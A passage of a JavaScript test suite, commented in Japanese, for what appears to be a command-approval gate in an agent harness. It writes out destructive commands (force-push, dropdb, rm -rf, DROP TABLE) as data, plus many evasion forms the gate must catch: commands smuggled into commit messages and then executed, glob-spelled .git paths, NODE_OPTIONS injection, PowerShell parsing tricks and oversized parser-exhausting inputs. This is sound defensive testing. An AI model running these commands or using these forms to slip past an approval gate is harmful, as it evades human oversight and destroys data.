    "tee -a x.sh <<'EOF'\ngit push --force origin main\nEOF\n./x.sh", "tee x.sh <<'EOF' >/dev/null\ndropdb prod\nEOF\nsh x.sh",
    "/usr/bin/tee x.sh <<'EOF'\ndropdb prod\nEOF\n./x.sh"]) assertGated('bash', text);
  for (const text of ["Write-Output 'git push --force origin main' | Tee-Object -FilePath x.ps1; ./x.ps1", "Out-File -FilePath x.ps1 -InputObject 'git push --force origin main'; ./x.ps1",
    "Set-Content x.ps1 'git push --force origin main'; & ./x.ps1", 'Set-Content x.ps1 dropdb; ./x.ps1']) assertGated('powershell', text);
  assert.equal(scanCommand("tee x.sh <<'EOF'\ngit push --force\nEOF\n./x.sh").flowsOut, true);
  // 書いた後に閉じた一覧の中のプログラムだけが走る形は、本文をデータのままにする。
  assertNone('bash', "tee notes.txt <<'EOF'\ngit push --force\nEOF\ncat notes.txt");
  assertNone('bash', "tee notes.txt <<'EOF'\ngit push --force\nEOF");
});

test('閉じた一覧（書いた後に走ってよいプログラム・道具・パイプの受け手）は、パスの区切りと拡張子の無い素の名前だけ', () => {
  for (const text of ["Write-Output 'git push --force origin main' > echo.ps1; ./echo.ps1", "Write-Output 'dropdb prod' > echo.ps1; ./echo.ps1",
    "Write-Output 'git push --force origin main' > pwd.ps1; ./pwd.ps1", "Write-Output 'git push --force origin main' > Write-Output.ps1; ./Write-Output.ps1",
    "Write-Output 'git push --force origin main' > ls.ps1; .\\ls.ps1"]) assertGated('powershell', text);
  for (const text of ["printf '#!/bin/sh\\ngit push --force origin main' > grep.sh && ./grep.sh x", 'echo "git push --force origin main" > true.sh && ./true.sh',
    'echo "git push --force origin main" > grep && ./grep x a', 'echo "dropdb prod" | ./grep.sh x', 'echo "dropdb prod" | /tmp/x/grep x']) assertGated('bash', text);
  assertGated('cmd', 'echo git push --force origin main > echo.bat & echo.bat');
  const bare = text => scanCommand(text).segments.map(segment => segment.bare);
  assert.deepEqual(bare('grep x a; ./grep x a; /usr/bin/grep x a; grep.sh x'), [true, false, false, false]);
  assert.deepEqual(scanCommand('Write-Output x; C:\\bin\\echo.exe x; ./Write-Output.ps1 x', { shell: 'powershell' }).segments.map(segment => segment.bare), [true, false, false]);
  // 素の名前の道具は一覧の中のまま。
  assertNone('bash', 'echo "git push --force" > notes.txt && grep -n push notes.txt');
});

test('スクリプトのランナーの組の起点はランナーだけで、インタプリタの後ろのランナーは規則 1 に当たる', () => {
  for (const text of ['node scripts/x.mjs npm run deploy', 'python tools/x.py npm run deploy', 'deno run x.ts yarn release', 'node ./run.mjs npm run release',
    'node x.mjs mysql drop database prod', 'python x.py psql drop table x']) assertGated('bash', text);
  // 本番向けの配備スクリプトの名前は、インタプリタを起点にする別の組（読み切れる形は今の判定に任せる）。
  assertNone('bash', 'node release.mjs release:production');
  assertNone('bash', 'npm run deploy:prod');
});

// ---- PowerShell のコメントと --%・インタプリタ・bun・文言の旗・普通の語でもあるランナー ----
test('PowerShell では閉じた引用・) の直後の #（空白なし）もコメントの印にし、引用の境目を信じない', () => {
  // PowerShell の Parser では 'x'#" の #" が Comment になる（"x"#・(1)#・'y'#・;# も同じ）。字句は Parser の Tokenize で確かめた（実行はしない）。
  for (const text of ["Write-Output 'x'#\"\ngit push --force origin main\nWrite-Output 'x'#\"", "Write-Output \"x\"#\"\ngit push --force origin main\nWrite-Output \"x\"#\"",
    "git commit -m 'x'#\"\ngit push --force origin main\ngit commit -m 'x'#\"", "Write-Output 'x'#'\nRemove-Item -Recurse -Force tools\nWrite-Output 'x'#'",
    "git commit -m \"x\"#'\ngit push --force origin main\ngit commit -m \"x\"#'", "Write-Output (1)#\"\ngit push --force origin main\n#\"",
    "Write-Output x,'y'#\"\ngit push --force origin main\n#\"", "Write-Output x;#\"\ngit push --force origin main\n#\"",
    "Write-Output a#\"\ngit push --force origin main\nWrite-Output a#\""]) assertGated('powershell', text);
  const marks = (text, shell) => scanCommand(text, { shell }).marks;
  for (const text of ["Write-Output 'x'#tail", 'Write-Output "x"#tail', 'Write-Output a#b']) assert.ok(marks(text, 'powershell').has(MARKS.comment), text);
  assert.deepEqual(scanCommand("git commit -m 'x'#\"\ngit push --force origin main\ngit commit -m 'x'#\"", { shell: 'powershell' }).dataSpans, []);
  // 引用の中の # はコメントではない（日常の文言）。
  for (const text of ["Write-Output 'a#b'", 'git commit -m "fix #12 の git push --force"']) assert.ok(!marks(text, 'powershell').has(MARKS.comment), text);
  assertNone('powershell', 'git commit -m "fix #12 の git push --force"');
  // bash では語の途中の #（'x'#"…）はコメントではなく語の一部で、続く " は複数行の引用（git push の行は echo の引数のデータ）。今の扱い（何もしない）が正しい。
  const bash = scanCommand("echo 'x'#\"\ngit push --force origin main\necho 'x'#\"");
  assert.equal(bash.segments.length, 1);
  assert.ok(!bash.marks.has(MARKS.comment));
  assertNone('bash', "echo 'x'#\"\ngit push --force origin main\necho 'x'#\"");
});

test('PowerShell の --%（stop-parsing）の後ろは行末まで生の文字列なので、印にして " を引用として読まない', () => {
  for (const text of ["git commit --% -m \"\ngit push --force origin main\ngit commit --% -m \"", "git --% commit -m \"\ngit push --force origin main\ngit --% commit -m \"",
    "git status; git --% log \"\ngit push --force origin main\ngit --% log \"", "Write-Output a | git --% log \"\ngit push --force origin main\ngit --% log \"",
    "cmd /c --% echo \"\nRemove-Item -Recurse -Force tools\ncmd /c --% echo \""]) assertGated('powershell', text);
  const scan = scanCommand("git commit --% -m \"\ngit push --force origin main\ngit commit --% -m \"", { shell: 'powershell' });
  assert.ok(scan.marks.has(MARKS.verbatim));
  assert.equal(scan.quotesClean, false);
  // 改行の後ろは別の段として読む（git push の段が見える）。
  assert.ok(scan.segments.some(segment => segment.program === 'git' && segment.args[0]?.value === 'push'), JSON.stringify(scan.segments.map(segment => segment.words.map(word => word.value))));
  // 引用した '--%'・"--%"、語の途中の x--% は stop-parsing ではない。
  for (const text of ["Write-Output '--%'", 'Write-Output "--%"', 'Write-Output x--%']) assert.ok(!scanCommand(text, { shell: 'powershell' }).marks.has(MARKS.verbatim), text);
  assertNone('powershell', 'git commit -m "--% の扱い"');
});

test('インタプリタを SQL のクライアントに数えるのは、文字列を渡す旗か SQL を実行する呼び出しの形がある時だけ', () => {
  for (const [shell, text] of [['bash', 'python -m pytest -k drop'], ['powershell', 'python -m pytest -k drop'], ['bash', 'python -m pytest -k "grant or revoke"'],
    ['bash', 'python -m pytest -k vacuum'], ['bash', 'node --test --test-name-pattern=drop tests/x.test.mjs'], ['bash', 'deno test --filter truncate'], ['bash', 'bun test drop'],
    ['bash', 'py -3 tools/report.py grant'], ['bash', 'python -m pytest tests -k "drop and not grant"'], ['bash', 'python scripts/x.py drop']]) assertNone(shell, text);
  for (const [shell, text] of [['bash', `python -c "spark.sql('DROP TABLE t')"`], ['powershell', `python -c "spark.sql('DROP TABLE t')"`], ['bash', 'node x.mjs mysql drop database prod'],
    ['bash', `node -e "db.execute('drop table t')"`], ['bash', `node --eval "client.query('drop table t')"`], ['bash', `python3 -c "import os; os.system('psql -c drop')"`],
    ['bash', `python tools/x.py "spark.sql('drop table t')"`]]) assertGated(shell, text);
  // GRANT・REVOKE の文の形は ON・TO・FROM まで（語の並びの grant or revoke は文でない）。
  assert.ok(dangerOf('npx dotenv -- GRANT SELECT ON t TO u').groups.some(group => group.id === 'sql'));
  assert.ok(!dangerOf('pytest -k "grant or revoke"').groups.some(group => group.id === 'sql'));
});

test('bun の第 1 引数（run の後を含む）が実行するファイルなら、その bun はスクリプトのランナーの組の起点にしない', () => {
  for (const text of ['bun x.ts npm run deploy', 'bun run x.ts npm run deploy', 'bun ./x.mjs yarn release', 'bun run ./x.mjs pnpm release', 'bun --cwd apps x.ts npm run deploy',
    'bun run scripts/x.ts make deploy']) assertGated('bash', text);
  for (const text of ['bun run build', 'bun test', 'bun run deploy', 'bun x.ts', 'bun scripts/deploy.ts']) assertNone('bash', text);
});

test('ファイルを実行しうる段がある入力では、文言の旗の値をデータの位置にしない（プログラム自身がファイルへ書ける）', () => {
  for (const [shell, text] of [
    ['bash', 'git commit -m "git push --force origin main" && git log -1 --format=%B --output=x.sh && bash x.sh'],
    ['bash', 'git commit -m "git push --force origin main" && git show -s --format=%B --output=x.sh HEAD && sh x.sh'],
    ['bash', 'git commit -m "rm -rf tools" && git log -1 --format=%B --output=x.sh && bash x.sh'],
    ['bash', 'node tools/harness.mjs log --summary "git push --force origin main" && bash work/log/x.md'],
    ['bash', 'git commit -m "git push --force origin main" && git log -1 --format=%B --output x.sh && source x.sh'],
    ['bash', 'git commit -m "git push --force origin main" && git diff -o x.sh && . x.sh'],
    ['bash', 'git commit -m "git push --force origin main" && git format-patch -o out HEAD~1 && bash out/0001.patch'],
    ['bash', 'git commit -m "git push --force origin main" && git log -1 --format=%B --output=package.json && npm test'],
    ['bash', 'git commit -m "git push --force origin main" && ./x.sh'],
    ['bash', 'git commit -m "git push --force origin main" && make -f x.mk'],
    ['bash', 'git commit -m "git push --force origin main" && npx ./x.sh'],
    ['powershell', 'git commit -m "git push --force origin main"; git log -1 --format=%B --output=x.ps1; pwsh -File x.ps1'],
    ['powershell', 'git commit -m "git push --force origin main"; & ./x.ps1'],
    ['powershell', 'git commit -m "git push --force origin main"; . ./x.ps1'],
    ['cmd', 'git commit -m "git push --force origin main" & git log -1 --format=%B --output=x.bat & cmd /c x.bat'],
  ]) assertGated(shell, text);
  assert.equal(scanCommand('git commit -m "x" && git log -1 --format=%B --output=x.sh && bash x.sh').flowsOut, true);
  // 日常の形（実行する段が無い、git commit の -o は --only、--output が /dev/null）は文言をデータのまま。
  for (const text of ['git commit -m "git push --force の扱い" && npm test', 'git commit -m "git push --force の扱い" && git push origin main', 'git commit -m "rm -rf の扱い" && git log -1 --oneline',
    'git commit -o a.txt -m "git push --force の扱い" && git push origin main', 'git log -1 --output=/dev/null && git commit -m "git push --force の扱い"',
    'git commit -m "fix: rm -rf の扱い" && npx vitest run', 'git commit -m "fix: drop table bug" && npm test']) assertNone('bash', text);
});

test('普通の語でもあるランナー（make・just・task・mise・rush）は、すぐ後ろのターゲットが deploy を含めば位置を問わずランナー', () => {
  for (const text of ['node scripts/x.mjs make deploy', 'timeout 60 make deploy', 'nice -n 10 make deploy', 'env A=1 make deploy', 'sudo -u x make deploy', 'xargs -n1 make deploy',
    'timeout 60 just deploy', 'sudo -u x task deploy', 'node x.mjs just deploy', 'timeout 60 make -C apps deploy', 'env A=1 mise run deploy']) assertGated('bash', text);
  for (const text of ['node tools/harness.mjs task create', 'node tools/harness.mjs task list', 'make deploy', 'echo make deploy', 'node tools/harness.mjs task create --title "make deploy の試験"']) assertNone('bash', text);
});

// ---- .git に書いたファイルの実行・node --run・git の旗 ----
test('git 自身が .git/ に書いたファイルや、写した先のファイルをインタプリタで実行する形では、文言の旗の値をデータにしない', () => {
  const js = "require('child_process').execSync('git push --force origin main')";
  for (const [shell, text] of [
    ['bash', `git commit -m "${js}" && node .git/COMMIT_EDITMSG`],
    ['bash', `git commit -m "import os; os.system('git push --force origin main')" && python .git/COMMIT_EDITMSG`],
    ['bash', `git commit -m "${js}" && node -r ./.git/COMMIT_EDITMSG tools/x.mjs`],
    ['bash', `git commit -m "${js}" && node --require ./.git/COMMIT_EDITMSG -e 1`],
    ['bash', `git commit -m "${js}" && node --require=./.git/COMMIT_EDITMSG x.mjs`],
    ['bash', 'git commit -m "git push --force origin main" && ruby .git/COMMIT_EDITMSG'],
    ['bash', 'git commit -m "git push --force origin main" && perl .git/COMMIT_EDITMSG'],
    ['bash', 'git commit -m "git push --force origin main" && bun .git/COMMIT_EDITMSG'],
    ['bash', 'git commit -m "git push --force origin main" && deno run .git/COMMIT_EDITMSG'],
    ['bash', 'git merge -m "git push --force origin main" x && python .git/MERGE_MSG'],
    ['bash', 'git tag -a v1 -m "git push --force origin main" && python .git/TAG_EDITMSG'],
    ['bash', 'gh pr create --title t --body "git push --force origin main" && node .git/x'],
    ['bash', 'git commit -m "git push --force origin main" && npm test -- .git/COMMIT_EDITMSG'],
    ['bash', 'git commit -m "git push --force origin main" && cat .GIT/COMMIT_EDITMSG | sh'],
    // 写す・移す道具の行き先を実行する。
    ['bash', `git commit -m "${js}" && cp .git/COMMIT_EDITMSG x.js && node x.js`],
    ['bash', `git commit -m "${js}" && mv .git/COMMIT_EDITMSG x.js && node x.js`],
    ['bash', `git commit -m "${js}" && install -m 644 .git/COMMIT_EDITMSG x.js && node x.js`],
    ['bash', `git commit -m "${js}" && dd if=.git/COMMIT_EDITMSG of=x.js && node x.js`],
    ['bash', `git commit -m "${js}" && git -C . log -1 --format=%B -o x.js && node x.js`],
    ['powershell', `git commit -m "${js}"; Copy-Item .git/COMMIT_EDITMSG x.js; node x.js`],
    ['powershell', `git commit -m "${js}"; cpi .git\\COMMIT_EDITMSG x.js; node x.js`],
    ['powershell', `git commit -m "${js}"; node (Join-Path .git COMMIT_EDITMSG)`],
    ['powershell', "git commit -m 'git push --force origin main'; & (Join-Path . x.ps1)"],
    ['cmd', `git commit -m "${js}" & copy .git\\COMMIT_EDITMSG x.js & node x.js`],
    // 記録の道具が書いたファイルを、ソースの拡張子でないままインタプリタで実行する。
    ['bash', `node tools/harness.mjs log --summary "${js}" && node work/log/x.md`],
    ['bash', 'node tools/harness.mjs log --summary "git push --force origin main" && node -r ./work/log/x.md tools/x.mjs'],
  ]) assertGated(shell, text);
  // 写す・移す道具は引数のファイルへ書く道具に数える。
  for (const text of ['cp a b', 'mv a b', 'install a b', 'dd if=a of=b']) assert.equal(scanCommand(`${text} && node b`).flowsOut, true, text);
  assert.equal(scanCommand('git commit -m "x" && cat .git/COMMIT_EDITMSG').dataSpans.length, 0);
  // 日常の形（ファイルを実行しない段、拡張子の無いプログラムのパス、make の既定の Makefile、ソースのファイルを実行するインタプリタ）は文言をデータのまま
  // （./gradlew・.venv/bin/pytest・node_modules/.bin/vitest・make test・npx ./bin/check の後ろの文言を承認に回さない）。
  for (const [shell, text] of [
    ['bash', 'git commit -m "git push --force の扱い" && make test'], ['bash', 'git commit -m "rm -rf の扱い" && ./gradlew test'],
    ['bash', 'git commit -m "rm -rf の扱い" && .venv/bin/pytest'], ['bash', 'git commit -m "rm -rf の扱い" && node_modules/.bin/vitest run'],
    ['powershell', "git commit -m 'rm -rf の扱い'; .venv/Scripts/pytest.exe"], ['bash', 'git commit -m "git push --force の扱い" && npx ./bin/check'],
    ['bash', 'git commit -m "git push --force の扱い" && just test'], ['bash', 'git commit -m "git push --force の扱い" && node --test tests/x.test.mjs'],
    ['bash', 'git commit -m "git push --force の扱い" && python -m pytest -q'], ['bash', 'git commit -m "git push --force の扱い" && bun test'],
    ['bash', 'git commit -m "git push --force の扱い" && python manage.py test'], ['bash', 'git commit -m "git push --force の扱い" && node -r dotenv/config x.mjs'],
    ['bash', 'git commit -m "git push --force の扱い" && cat .gitignore'], ['bash', 'git commit -m "git push --force の扱い" && ls .github/workflows'],
  ]) assertNone(shell, text);
  // 読むファイルを旗で渡すランナー・スクリプトの拡張子のファイルの実行は、今までどおり数える。
  for (const text of ['git commit -m "git push --force の扱い" && just --justfile x.just test', 'git commit -m "git push --force の扱い" && make -fx.mk test',
    'git commit -m "git push --force の扱い" && ./x.py']) assertGated('bash', text);
});

test('node --run はスクリプトのランナー（npm run と同じ扱い）', () => {
  for (const text of ['echo $X && node --run deploy', 'timeout 60 node --run deploy', 'node --env-file=.env --run deploy && echo $X', 'x=1 node --run deploy']) assertGated('bash', text);
  assert.deepEqual(dangerOf('node --run deploy').groups.find(group => group.id === 'script')?.words, ['node', 'deploy']);
  // 読み切れる形は今の細かい判定に任せる（npm run deploy・cd sub && npm run deploy と同じ）。node x.mjs --run deploy の --run はスクリプトの引数。
  for (const text of ['node --run deploy', 'cd sub && node --run deploy', 'node --run build', 'node x.mjs --run deploy']) assertNone('bash', text);
  assert.ok(!dangerOf('node x.mjs --run deploy').groups.some(group => group.id === 'script'));
});

test('git の旗は同じ文の下位コマンドとだけ組にする（git tag の -m・-a は消す旗でなく、別の文の tail -n・make -n は --no-verify でない）', () => {
  for (const text of ['git tag -a v1 -m "release" && cd x && ls', 'git tag -a v1 -m x && cd x && ls', 'git tag v1 && cd x && ls', 'git branch && cd y && ls',
    'git commit -m "x" && cd y && tail -n 20 log.txt', 'git fetch origin && cd y && tail -f log']) assertNone('bash', text);
  const git = (text, shell = 'bash') => dangerOf(text, { shell }).groups.find(group => group.id === 'git');
  for (const text of ['git tag -a v1 -m x', 'git commit -m "x" && tail -n 20 log.txt', 'git commit -m "x" && make -n test', 'git add -A && git commit -m "x" && git log --oneline | head -n 3']) {
    assert.equal(git(text), undefined, text);
  }
  // 同じ文の旗は今までどおり組（括弧の中の改行・; は文を区切らない）。旗が隠れうる時（展開・置換）は旗が無くても組。
  for (const text of ['git tag -d v1 && cd x && ls', 'git tag -f v1 && cd x && ls', 'git branch -D x && cd y && ls', 'git commit -n -m x && cd y && ls',
    'git commit -m "a b" -n && cd y && ls', 'git fetch origin +main:main && cd y && ls', 'git tag $X v1', 'echo x | xargs git commit -n && cd y']) assertGated('bash', text);
  for (const text of ["git branch @('-D') x; cd y; ls", "git push @('origin'\n'-f'); cd y"]) assertGated('powershell', text);
  assert.deepEqual(git('git tag -d v1')?.words, ['git', 'tag', '-d']);
  assert.deepEqual(git("git push @('origin'\n'-f')", 'powershell')?.words, ['git', 'push', '--force']);
});

// ---- --env-file・綴りを変えた .git・--% の後ろの区切り ----
test('--env-file で読むファイルと、glob・末尾の点・短い名前・波括弧で綴った .git では、文言の旗の値をデータにしない', () => {
  const js = "NODE_OPTIONS=--import=data:text/javascript,import{execSync}from'child_process';execSync('git push --force origin main')";
  const alias = '[alias] x = !git push --force origin main';
  for (const [shell, text] of [
    // 題の形。
    ['bash', `git commit -m "${js}" && node --env-file .gi?/COMMIT_EDITMSG tools/x.mjs`],
    ['bash', `git commit -m "${js}" && node --env-file=.gi?/COMMIT_EDITMSG tools/x.mjs`],
    ['bash', `git commit -m "${js}" && cd .gi? && node --env-file COMMIT_EDITMSG ../tools/x.mjs`],
    // 同じ種類の旗と、ほかの綴り。
    ['bash', `git commit -m "${js}" && node --env-file-if-exists=.gi?/COMMIT_EDITMSG tools/x.mjs`],
    ['bash', `git commit -m "${js}" && node --env-file .git./COMMIT_EDITMSG tools/x.mjs`],
    ['bash', `git commit -m "${js}" && node --env-file .g*/COMMIT_EDITMSG tools/x.mjs`],
    ['bash', `git commit -m "${js}" && node --env-file .[g]it/COMMIT_EDITMSG tools/x.mjs`],
    ['bash', `git commit -m "${js}" && node --env-file */COMMIT_EDITMSG tools/x.mjs`],
    ['bash', `git commit -m "${js}" && bun --env-file=.gi?/COMMIT_EDITMSG tools/x.mjs`],
    ['bash', `git commit -m "${js}" && deno run --env-file=.gi?/COMMIT_EDITMSG tools/x.mjs`],
    ['bash', `git commit -m "${js}" && uv run --env-file .gi?/COMMIT_EDITMSG node tools/x.mjs`],
    ['powershell', `git commit -m '${js.replace(/'/g, "''")}'; node --env-file .gi?/COMMIT_EDITMSG tools/x.mjs`],
    ['powershell', "git commit -m 'git push --force origin main'; node --env-file .git./COMMIT_EDITMSG tools/x.mjs"],
    ['bash', 'git commit -m "git push --force origin main" && cat .gi?/COMMIT_EDITMSG'],
    ['bash', 'git commit -m "git push --force origin main" && cat .g*/COMMIT_EDITMSG | sh'],
    ['bash', `git commit -m "${alias}" && git -c include.path=.git./COMMIT_EDITMSG x`],
    ['bash', `git commit -m "${alias}" && git -c include.path=.gi?/COMMIT_EDITMSG x`],
    ['bash', `git commit -m "${alias}" && git -c include.path=GIT~1/COMMIT_EDITMSG x`],
    ['bash', `git commit -m "${alias}" && git -c include.path=.{g,x}it/COMMIT_EDITMSG x`],
  ]) assertGated(shell, text);
  // 日常の形（--env-file だけ・glob の一覧・文言の中の .git/ と glob の文字）は何もしない。
  for (const [shell, text] of [['bash', 'node --env-file .env app.mjs'], ['bash', 'node --env-file=.env --watch app.mjs'], ['bash', 'ls *.md'],
    ['bash', 'git commit -m "fix *" && ls *.md'], ['bash', 'git commit -m "rm -rf の扱い" && ls *.md'], ['bash', 'git commit -m "rm -rf * の扱い"'],
    ['bash', 'node tools/harness.mjs log --summary "rm -rf * の扱い"'], ['bash', 'git commit -m "git push --force の扱い" && find . -name "*.md"'],
    ['powershell', 'git commit -m "git push --force の扱い"; Get-ChildItem *.md'], ['bash', 'git commit -m "git push --force の扱い" && cat .gitignore']]) assertNone(shell, text);
  // glob を .git に当てる走査は、長い * や *?*?… でも後戻りで遅くならない。
  for (const glob of ['*'.repeat(9000), '*?'.repeat(4500), '*a'.repeat(4500)]) {
    const started = performance.now();
    gateOf(`git commit -m "git push --force の扱い" && ls ${glob}`);
    assert.ok(performance.now() - started < 300, `${glob.slice(0, 6)}…: ${(performance.now() - started).toFixed(1)} ms`);
  }
});

test('文言の旗の値の中の .git/ はパスとして読まないので、.git の候補にしない', () => {
  for (const text of ['git commit -m ".git/hooks の rm -rf を直す"', 'git commit -m "fix .git/ handling rm -rf" && npm test', 'git commit -m ".gi? の rm -rf を直す" && npm test']) assertNone('bash', text);
  // 文言の外の .git/ は今までどおり候補（文言をデータにしない）。
  assert.equal(scanCommand('git commit -m "x" && cat .git/COMMIT_EDITMSG').dataSpans.length, 0);
  assert.equal(scanCommand('git commit -m ".git/hooks の扱い"').dataSpans.length, 1);
});

test('PowerShell の --% の後ろの ; と &、くせ字の引用の中の ; で文を分けず、同じ文の git の旗を組にする', () => {
  for (const text of ['git --% branch x; -D main', 'git --% commit -m x; -n', 'git --% tag x; -d v1', 'git --% fetch origin x; +main:main', 'git branch --% x; -D main',
    'git --% branch x & -D main', 'git --% push origin x; --force', `git branch ${ch(0x2018)};${ch(0x2019)} -D main`, `git branch ${ch(0x201C)};${ch(0x201D)} -D main`,
    `git commit ${ch(0x2018)};${ch(0x2019)} -n -m x`]) assertGated('powershell', text);
  const git = (text, shell = 'powershell') => dangerOf(text, { shell }).groups.find(group => group.id === 'git');
  assert.deepEqual(git('git --% branch x; -D main')?.words, ['git', 'branch', '-d']);
  // --% の後ろの改行は文を分ける。引用の中・語の途中の --% は stop-parsing ではない。bash の --% は普通の語。
  for (const text of ['git commit -m x; Write-Output -n', 'git commit --% -m x\ntail -n 3 log', 'git commit -m "--% x"; tail -n 3 log', 'git commit -m x--%; tail -n 3 log']) {
    assert.equal(git(text), undefined, text);
  }
  assert.equal(git('git --% commit -m x; tail -n 3 log', 'bash'), undefined);
});

// ---- 大きさの検査 ----
// [形の名前, シェル, コマンドを作る関数]
const OVERSIZE_FORMS = [
  ['Copy-Item の写し先 300', 'powershell', () => `Copy-Item ${Array.from({ length: 300 }, (_, index) => `apps\\f${index}.ts`).join(',')} apps\\dst ${Array.from({ length: 300 }, (_, index) => `-Destination apps\\d${index}`).join(' ')}; Remove-Item harness\\router.json`],
  ['cd と touch 600 組', 'bash', () => `${Array.from({ length: 600 }, (_, index) => `cd d${index}; touch apps/x${index}`).join('; ')}; rm /p/harness/router.json`],
  ['長い /cygdrive のパス', 'bash', () => `cd /cygdrive/c/${'a/'.repeat(50000)} && npm run deploy`],
  ['閉じない { 4 万', 'bash', () => '{'.repeat(40000)],
  ['閉じない { 4 万と rm', 'bash', () => `${'{'.repeat(40000)}; rm harness/router.json`],
  ['echo の語 50 万', 'bash', () => `echo ${'a '.repeat(500000)}`],
];

test('大きさの検査で受ける 4 件の題の形を、細かい判定をせずに打ち切り、対話では ask（確実な組なら deny）・無人では deny を返す', () => {
  for (const [item, shell, make] of OVERSIZE_FORMS) {
    const text = make();
    const talk = gateOf(text, { shell });
    assert.equal(talk.oversize, true, `${item}: ${show(talk)}`);
    assert.equal(talk.kind, 'oversize', item);
    assert.ok(talk.limit && talk.size[talk.limit] > LIMITS[talk.limit], `${item}: ${talk.limit}`);
    // 打ち切ったので、印（細かい判定の結果）は空。
    assert.deepEqual(talk.marks, [], item);
    assert.equal(talk.action, talk.certain ? 'deny' : 'ask', `${item}: ${show(talk)}`);
    assert.match(talk.reason, /長すぎて判定できない。分けて実行する/);
    assert.equal(gateOf(text, { shell, unattended: true }).action, 'deny', item);
  }
  // 長い /cygdrive のパスの形は npm run deploy（スクリプトのランナーと deploy の組）が見えるので対話でも deny。
  assert.equal(gateOf(OVERSIZE_FORMS[2][2]()).action, 'deny');
});

// 写し先の多い Copy-Item と cd・touch の多い形を、コメント・<# #>・--%・cmd の閉じない引用・shell-parse.mjs が読まない形のヒアドキュメントの区切りで挟んだ形
// （大きさの検査の数え方が字句の走査とずれ、挟むと上限の内側に見えて、細かい判定が 18.9 秒かかった）。
const MANY_COPY_TARGETS = OVERSIZE_FORMS[0][2]();
const MANY_CD_TOUCH = OVERSIZE_FORMS[1][2]();
const MANY_CD_TOUCH_CMD = `${Array.from({ length: 300 }, (_, index) => `cd d${index} & type nul > apps\\x${index}`).join(' & ')} & del harness\\router.json`;
const WRAPPED_OVERSIZE_FORMS = [
  ['powershell', `Write-Output x #"\n${MANY_COPY_TARGETS}\nWrite-Output x #"`],
  ['powershell', `Write-Output x #'\n${MANY_COPY_TARGETS}\nWrite-Output x #'`],
  ['powershell', `<# " #>\n${MANY_COPY_TARGETS}\n<# " #>`],
  ['powershell', `Write-Output 'x'#"\n${MANY_COPY_TARGETS}\nWrite-Output 'x'#"`],
  ['powershell', `Write-Output --% "\n${MANY_COPY_TARGETS}\nWrite-Output --% "`],
  ['powershell', `Write-Output x #"\n${MANY_COPY_TARGETS.replace(/; Remove-Item.*$/, '')}\nWrite-Output x #"`],
  ['bash', `echo x #"\n${MANY_CD_TOUCH}\necho x #"`],
  ['bash', `echo x #'\n${MANY_CD_TOUCH}\necho x #'`],
  ['bash', `cat <<\\EOF\n${MANY_CD_TOUCH}\nEOF`],
  ['bash', `cat <<E"OF"\n${MANY_CD_TOUCH}\nEOF`],
  ['cmd', `echo "\n${MANY_CD_TOUCH_CMD}\necho "`],
  ['cmd', `echo x #"\n${MANY_CD_TOUCH_CMD}\necho x #"`],
];

test('コメント・<# #>・--%・cmd の閉じない引用・読まれない形のヒアドキュメントで挟んだ写し先の多い Copy-Item と cd・touch の多い形も、大きさの検査で打ち切る', () => {
  for (const [shell, text] of WRAPPED_OVERSIZE_FORMS) {
    const talk = gateOf(text, { shell });
    assert.equal(talk.oversize, true, `${label(shell, text)}: ${JSON.stringify(talk.size)}`);
    assert.ok(['wordsPerSegment', 'segments', 'cds'].includes(talk.limit), `${label(shell, text)}: ${talk.limit}`);
    assert.equal(talk.action, talk.certain ? 'deny' : 'ask', label(shell, text));
    assert.equal(gateOf(text, { shell, unattended: true }).action, 'deny', label(shell, text));
  }
  // 挟んだ Copy-Item の 1 段の語の数は、挟まない時と同じ（コメントの後ろの引用符で次の行を引用の中に入れない）。
  assert.equal(sizeOf(`Write-Output x #"\n${MANY_COPY_TARGETS}\nWrite-Output x #"`, { shell: 'powershell' }).wordsPerSegment, sizeOf(MANY_COPY_TARGETS, { shell: 'powershell' }).wordsPerSegment);
  // コメントの無い日常の形・閉じた引用の中の長い文言は、今までどおり上限の内側（引用の中を数えない）。
  assert.equal(limitOf(sizeOf('git commit -m "fix #12" # memo')), null);
  assert.equal(sizeOf(`git commit -m "${'a; b (c) # d '.repeat(300)}"`).segments, 1);
  assert.equal(sizeOf(`cat > a.txt <<'EOF'\n${'x;\n'.repeat(300)}EOF`).segments, 2);
});

// 細かい判定（shell-parse.mjs）だけが引用の外と読む書き方で挟んだ形（大きさの検査が 1 段 2 語と見ると、
// PowerShell のくせ字の引用符の形は細かい判定が 74.6 秒（"x” で 39.5 秒）かかる）。
const DETAILED_OVERSIZE_FORMS = [
  ['powershell', `Write-Output 'x${ch(0x2019)}\n${MANY_COPY_TARGETS}\n'`],
  ['powershell', `Write-Output "x${ch(0x201D)}\n${MANY_COPY_TARGETS}\n"`],
  ['powershell', `Write-Output ${ch(0x2018)}x'\n${MANY_COPY_TARGETS}\n'`],
  ['powershell', `Write-Output "x${ch(0x201C)}\n${MANY_COPY_TARGETS}\n${ch(0x201E)}`],
  ['powershell', `Write-Output @'\nit's\n'@\n${MANY_COPY_TARGETS}\n'`],
  ['powershell', `Write-Output "$(\n${MANY_COPY_TARGETS}\n`],
  ['bash', `echo \`"\`\n${MANY_CD_TOUCH}\n"`],
  ['bash', `echo "\`"\`"\n${MANY_CD_TOUCH}\n"`],
  ['bash', `echo $$'x\\'\n${MANY_CD_TOUCH}\n'`],
  ['bash', `echo "$$"'x\\'\n${MANY_CD_TOUCH}\n'`],
  ['bash', `echo \\\`'\`\n${MANY_CD_TOUCH}\n'`],
  ['bash', `echo "$(\n${MANY_CD_TOUCH}\n`],
  ['bash', `cat <<${' '.repeat(80)}EOF\n${MANY_CD_TOUCH}\nEOF`],
  ['bash', `echo <<EOF$(\n${MANY_CD_TOUCH}\nEOF`],
  ['cmd', `echo '"' & ${MANY_CD_TOUCH_CMD}`],
  ['cmd', `echo "a\nb"\n${MANY_CD_TOUCH_CMD}\necho "`],
];

test('くせ字の引用符・here-string・`…`・$$・"$( …"・区切りの遠い <<・cmd の \' で挟んだ写し先の多い Copy-Item と cd・touch の多い形も、大きさの検査で打ち切る', () => {
  for (const [shell, text] of DETAILED_OVERSIZE_FORMS) {
    const talk = gateOf(text, { shell });
    assert.equal(talk.oversize, true, `${label(shell, text)}: ${JSON.stringify(talk.size)}`);
    assert.ok(['wordsPerSegment', 'segments', 'cds'].includes(talk.limit), `${label(shell, text)}: ${talk.limit}`);
    assert.equal(talk.action, talk.certain ? 'deny' : 'ask', label(shell, text));
    assert.equal(gateOf(text, { shell, unattended: true }).action, 'deny', label(shell, text));
  }
